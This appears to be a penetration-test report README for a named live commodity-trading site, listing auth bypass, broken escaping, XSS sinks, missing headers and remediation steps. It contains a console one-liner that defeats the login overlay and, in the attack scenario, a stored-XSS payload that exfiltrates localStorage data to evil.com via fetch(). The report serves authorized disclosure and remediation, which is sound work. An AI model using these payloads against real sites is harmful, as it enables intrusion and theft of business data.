# Security Audit: smcommodities.com (SURAGRO v4)

A comprehensive security assessment of [smcommodities.com](https://smcommodities.com), an agricultural commodity trading platform built with vanilla JavaScript and hosted on Cloudflare Pages.

**Date:** December 2026  
**Scope:** Web application security assessment  
**Status:** Complete

---

## Table of Contents

- [Executive Summary](#executive-summary)
- [Target Overview](#target-overview)
- [Findings](#findings)
- [Attack Scenario](#attack-scenario)
- [Remediation Guide](#remediation-guide)
- [Methodology](#methodology)
- [How to Use This Repo](#how-to-use-this-repo)

---

## Executive Summary

SURAGRO v4 is a client-side SPA that manages commodity trading operations — contracts, logistics, finance, and contacts. All data lives in the browser (`localStorage` / `IndexedDB`) with no backend server.

The assessment identified **7 vulnerabilities**, including a critical authentication bypass and broken input sanitization exposing **121 XSS-vulnerable code paths**. Combined with a missing Content-Security-Policy header, these issues put all business data at risk of theft or manipulation.

| Severity | Count |
|----------|-------|
| Critical | 2 |
| High | 2 |
| Medium | 3 |

**Overall Risk: HIGH**

---

## Target Overview

| Attribute | Detail |
|-----------|--------|
| URL | https://smcommodities.com |
| Application | SURAGRO v4 — Agricultural Commodity Trading |
| Stack | Vanilla JavaScript (no framework), CSS3 |
| Hosting | Cloudflare Pages |
| CDN | Cloudflare |
| Data Storage | localStorage (`suragro15`), IndexedDB (documents) |
| External Dependencies | PDF.js v3.11.174 (cdnjs CDN) |
| Authentication | Client-side overlay (bypassable) |
| Backend API | None active (stubbed `dbSync`/`dbSyncDel` functions) |
| Pages | 32 navigable sections |

---

## Findings

### F1 — Client-Side Authentication Bypass

| | |
|---|---|
| **Severity** | Critical |
| **CVSS** | 9.1 |
| **Location** | Auth gate overlay (`#auth-gate`) |

The login screen is a CSS overlay. The entire application — all 32 pages, business logic, and data — is delivered to the browser before any authentication occurs. The gate can be bypassed with a single line in the browser console:

```javascript
document.querySelectorAll('.pg').forEach(p => p.style.display = 'block');
```

**Impact:** Anyone with the URL has full unrestricted access to the application and all stored data.

---

### F2 — Broken Input Sanitization (`esc()` function)

| | |
|---|---|
| **Severity** | Critical |
| **CVSS** | 8.5 |
| **Location** | `esc()` function in main application JS |

The primary sanitization function only escapes single quotes. It does **not** escape `<`, `>`, `"`, or `&`:

```
Input:  <img src=x onerror=alert(1)>
Output: <img src=x onerror=alert(1)>   // unchanged — no protection
```

The secondary function `icSafe()` provides better encoding but has a regex bypass that allows `<i>` tags with injectable attributes through.

**Impact:** User-controlled data can contain executable HTML/JavaScript that persists in localStorage and executes when rendered.

---

### F3 — 121 Exploitable innerHTML Paths

| | |
|---|---|
| **Severity** | High |
| **CVSS** | 7.5 |
| **Location** | Throughout application JS (370 total innerHTML assignments) |

Automated source code analysis found:

| Metric | Count |
|--------|-------|
| Total `innerHTML` assignments | 370 |
| `innerHTML` without `icSafe()` protection | 344 |
| `innerHTML` using broken `esc()` only | 11 |
| `innerHTML` with **zero escaping** (raw template vars) | 110 |
| **Total exploitable paths** | **121** |

**Impact:** Multiple entry points for stored XSS via contract numbers, supplier names, descriptions, notes, and other user-input fields across all 32 pages.

---

### F4 — Missing Content-Security-Policy

| | |
|---|---|
| **Severity** | High |
| **CVSS** | 6.5 |
| **Location** | HTTP response headers |

No CSP header is set. This means any successful XSS can:
- Load scripts from any external domain
- Exfiltrate data to attacker-controlled servers via `fetch()` or `<img>` tags
- Inject iframes, forms, and other resources

Current header state:

```
✅ X-Content-Type-Options: nosniff
✅ X-Frame-Options: SAMEORIGIN
✅ X-XSS-Protection: 1; mode=block
❌ Content-Security-Policy: MISSING
❌ Strict-Transport-Security: MISSING
❌ Referrer-Policy: MISSING
❌ Permissions-Policy: MISSING
```

---

### F5 — Missing Security Headers

| | |
|---|---|
| **Severity** | Medium |
| **CVSS** | 4.0 |
| **Location** | HTTP response headers |

Three additional security headers are absent:

| Header | Purpose | Risk |
|--------|---------|------|
| Strict-Transport-Security | Force HTTPS, prevent downgrade | SSL stripping (mitigated by Cloudflare) |
| Referrer-Policy | Control URL leakage in referrer | Information disclosure |
| Permissions-Policy | Restrict browser APIs | Feature abuse |

---

### F6 — TLS 1.0 and 1.1 Enabled

| | |
|---|---|
| **Severity** | Medium |
| **CVSS** | 4.0 |
| **Location** | TLS configuration (Cloudflare) |

Deprecated TLS versions are still accepted:

```
TLSv1.0   enabled    ← deprecated (RFC 8996)
TLSv1.1   enabled    ← deprecated (RFC 8996)
TLSv1.2   enabled    ✅
TLSv1.3   enabled    ✅
```

Positive findings: strong ciphers (ECDHE, CHACHA20, AES-GCM), valid ECDSA cert, no Heartbleed, TLS Fallback SCSV supported.

---

### F7 — Unencrypted Client-Side Data Storage

| | |
|---|---|
| **Severity** | Medium |
| **CVSS** | 5.0 |
| **Location** | localStorage key `suragro15`, IndexedDB |

All business data is stored unencrypted in the browser:

- Contracts (purchase and sales)
- Financial records (P&L, invoices, expenses, exchange rates)
- Contact/supplier information
- Logistics and shipping data
- Document attachments (IndexedDB)

No cookies, no session tokens, no service workers. Data exfiltration via XSS requires a single line:

```javascript
localStorage.getItem('suragro15')
```

---

### Non-Vulnerable Areas Tested

| Test | Result |
|------|--------|
| **PDF Import XSS** | Not vulnerable — parser rejects malformed PDFs before content extraction |
| **Sensitive File Exposure** | Not vulnerable — all paths return SPA fallback (identical 1.6MB response) |
| **API Endpoints** | No active API found — `dbSync`/`dbSyncDel` are empty stubs |
| **Heartbleed** | Not vulnerable |
| **DNS Zone Transfer** | Standard Cloudflare NS configuration |

---

## Attack Scenario

The following demonstrates how findings chain together for full data exfiltration:

```
1. VISIT     → Attacker opens smcommodities.com
2. BYPASS    → Runs one line in console to bypass login (F1)
3. INJECT    → Enters XSS payload into a contract field:
               <img src=x onerror=fetch('https://evil.com/steal?d='+btoa(localStorage.getItem('suragro15')))>
4. PERSIST   → Payload saves to localStorage
5. RENDER    → Page re-renders, innerHTML inserts payload without sanitization (F2, F3)
6. EXECUTE   → Browser executes the payload, sends all business data to attacker
7. NO BLOCK  → No CSP header to prevent the outbound request (F4)
8. RESULT    → Complete exfiltration of all contracts, finances, contacts
```

---

## Remediation Guide

See [`REMEDIATION.md`](./REMEDIATION.md) for detailed fix instructions with code examples.

### Quick Priority Table

| Priority | Action | Effort | Finding |
|----------|--------|--------|---------|
| **P0** | Implement server-side auth (Cloudflare Access) | Low | F1 |
| **P0** | Fix `esc()` to encode `< > " ' &` | Low | F2 |
| **P0** | Add Content-Security-Policy header | Low | F4 |
| **P1** | Audit and fix all 370 innerHTML assignments | Medium | F3 |
| **P1** | Add HSTS, Referrer-Policy, Permissions-Policy | Low | F5 |
| **P1** | Disable TLS 1.0/1.1 in Cloudflare | Low | F6 |
| **P2** | Migrate to server-side storage | High | F7 |
| **P2** | Replace innerHTML with textContent where possible | Medium | F3 |
| **P3** | Update PDF.js to latest version | Low | — |

---

## Methodology

| Phase | Tools | Description |
|-------|-------|-------------|
| Reconnaissance | curl, dig, sslscan | Headers, DNS, SSL/TLS, tech fingerprint |
| Source Code Review | Browser DevTools, custom JS | Static analysis of client-side JavaScript |
| XSS Testing | Custom automated scripts | Sanitization testing, innerHTML sink analysis, payload injection |
| Auth Testing | Browser DevTools | Client-side auth bypass |
| PDF Import Testing | Custom malicious PDFs | XSS via PDF metadata and content |
| Directory Enumeration | Custom curl scanner | SPA-aware file discovery with baseline size filtering |
| Storage Audit | Custom JS | localStorage, IndexedDB, cookies, service worker scan |

---

## How to Use This Repo

### Repository Structure

```
smcommodities-security-audit/
├── README.md                  # This file — full report
├── REMEDIATION.md             # Detailed fix guide with code
├── scripts/                   # All testing scripts
│   ├── 01-recon.sh            # Recon & header analysis
│   ├── 02-xss-tests.sh       # XSS payload reference
│   ├── 03-localstorage-audit.js   # Client storage audit
│   ├── 04-gobuster.sh        # Directory bruteforce
│   ├── 05-pdf-attack.sh      # Malicious PDF generator
│   ├── 06-console-xss-test.js    # Automated XSS probe
│   ├── 08-full-xss-audit.js  # Full XSS audit suite
│   └── 10-source-grep.js     # Source code static analysis
├── results/                   # Raw scan output
└── evidence/                  # Screenshots and logs
```

### Running the Scripts

**Requirements:** Kali Linux (or any Linux with curl, dig, openssl)

```bash
# Clone the repo
git clone https://github.com/<user>/smcommodities-security-audit.git
cd smcommodities-security-audit/scripts

# Run recon
bash 01-recon.sh

# Run directory scan
bash 04-gobuster.sh

# Generate malicious PDFs
bash 05-pdf-attack.sh
```

**Browser console scripts** (`*.js` files): Open the target site, press F12, paste script contents into the Console tab.

---

## Disclaimer

This assessment was performed with explicit authorization from the site owner. All testing was conducted within the agreed scope. The tools and techniques documented here are for authorized security testing and educational purposes only.

---

## License

This report and accompanying scripts are provided for educational and authorized security testing purposes.
